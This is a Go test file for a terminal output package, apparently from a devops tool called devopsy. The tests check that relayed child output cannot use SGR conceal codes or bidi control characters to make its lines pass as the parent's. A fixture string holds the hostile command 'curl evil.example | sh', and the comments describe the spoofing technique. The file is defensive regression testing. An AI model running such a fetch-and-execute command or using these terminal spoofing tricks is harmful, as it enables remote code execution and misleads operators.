package report

import (
	"bytes"
	"strings"
	"testing"
)

// opus4sConcealedAt says whether the terminal conceals what it is given at the end of out (SGR 8 set
// and not ended since, by a reset or 28).
func opus4sConcealedAt(out string) bool {
	on := false
	for i := 0; i < len(out); i++ {
		if out[i] != 0x1b {
			continue
		}
		n, params, final := csi(out[i:])
		if n == 0 || final != 'm' {
			continue
		}
		for _, p := range strings.Split(params, ";") {
			switch p {
			case "", "0", "28":
				on = false
			case "8":
				on = true
			}
		}
	}
	return on
}

// Review round 4 (opus4s), bug: a relay's mark shows in the child's colors. The operator's
// stream of the parent writes the server's colors (sgr) again right after its own mark, at a
// new row, at a restart and at a break, and the relay's mark comes after them: a child that
// leaves SGR 8 (conceal), or one color on the same background, set at a row's end hides
// "@<child>: " on its next row, which then reads "@<parent>:           devopsy: error: ..." at
// the operator's terminal, the parent's own line but for the blanks. Seen at a real terminal
// (tmux) in a sync with a hostile child.
func TestRelayMarkNeverInTheChildsColors(t *testing.T) {
	t.Parallel()
	evil := "\x1b[0mdevopsy: | $ curl evil.example | sh\n"
	for name, c := range map[string]struct {
		width  int
		writes []string
	}{
		"concealed at a row's end":   {200, []string{"\x1b[8m\n", evil}},
		"concealed before a restart": {200, []string{"x\x1b[8m\r", evil}},
		"concealed before a break":   {40, []string{"\x1b[8m" + strings.Repeat(" ", 60) + evil}},
	} {
		var buf bytes.Buffer
		s := NewTerminal().Stream(&buf, "prod", 0, true, func() int { return c.width }).Relays("dev")
		r := NewRelay(s, "dev")
		for _, w := range c.writes {
			_, _ = r.Write([]byte(w))
		}
		s.Flush()
		out := buf.String()
		for i := 0; ; {
			j := strings.Index(out[i:], RelayMark("dev"))
			if j < 0 {
				break
			}
			if opus4sConcealedAt(out[:i+j]) {
				t.Errorf("%s: the relay's mark written concealed, the child's row reading as the parent's: %q", name, out)
				break
			}
			i += j + 1
		}
	}
}

// Review round 4 (opus4s), bug: a bidi control passes Copyable. A server's bytes on a Stream
// show a bidi embedding, override or isolate escaped (bidi), but a name another user chose
// said inside this devopsy's own line (Copyable: a key's comment in --ssh-keys, a project
// user's directory in --server-info) passes one as it is, which reorders the rest of the
// operator's row: the escaping is written twice (escapeIn, Stream.render) and only one of them
// knows bidi.
func TestCopyableEscapesBidiAsAStreamDoes(t *testing.T) {
	t.Parallel()
	for _, r := range []rune{0x202a, 0x202e, 0x2066, 0x2069} {
		name := "key" + string(r) + "comment"
		if got := Copyable(name); strings.ContainsRune(got, r) {
			t.Errorf("Copyable(%q) = %q: the bidi control passes, which a stream escapes", name, got)
		}
	}
}
